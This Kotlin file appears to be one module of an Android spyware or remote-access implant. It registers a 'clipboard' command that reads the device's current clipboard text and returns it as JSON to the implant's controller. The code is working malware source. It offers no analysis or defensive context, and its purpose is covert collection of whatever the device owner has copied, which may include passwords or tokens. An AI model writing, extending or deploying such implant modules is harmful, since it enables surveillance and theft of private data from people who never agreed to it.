package com.platform.agent.modules

import android.content.ClipboardManager
import android.content.Context
import android.os.Handler
import android.os.Looper
import org.json.JSONObject
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

object ClipboardModule : ImplantModule {
    override val commandName = "clipboard"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val latch = CountDownLatch(1)
        val outRef = AtomicReference<JSONObject>(
            JSONObject().put("ok", false).put("error", "clipboard_timeout")
        )

        Handler(Looper.getMainLooper()).post {
            try {
                val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager
                val clip = cm?.primaryClip
                val text = if (clip != null && clip.itemCount > 0) {
                    clip.getItemAt(0)?.coerceToText(context)?.toString() ?: ""
                } else {
                    ""
                }
                outRef.set(
                    JSONObject()
                        .put("ok", true)
                        .put("has_text", text.isNotEmpty())
                        .put("text", text)
                )
            } catch (ex: Exception) {
                outRef.set(JSONObject().put("ok", false).put("error", ex.message ?: "clipboard_read_failed"))
            } finally {
                latch.countDown()
            }
        }

        latch.await(3, TimeUnit.SECONDS)
        return outRef.get()
    }
}
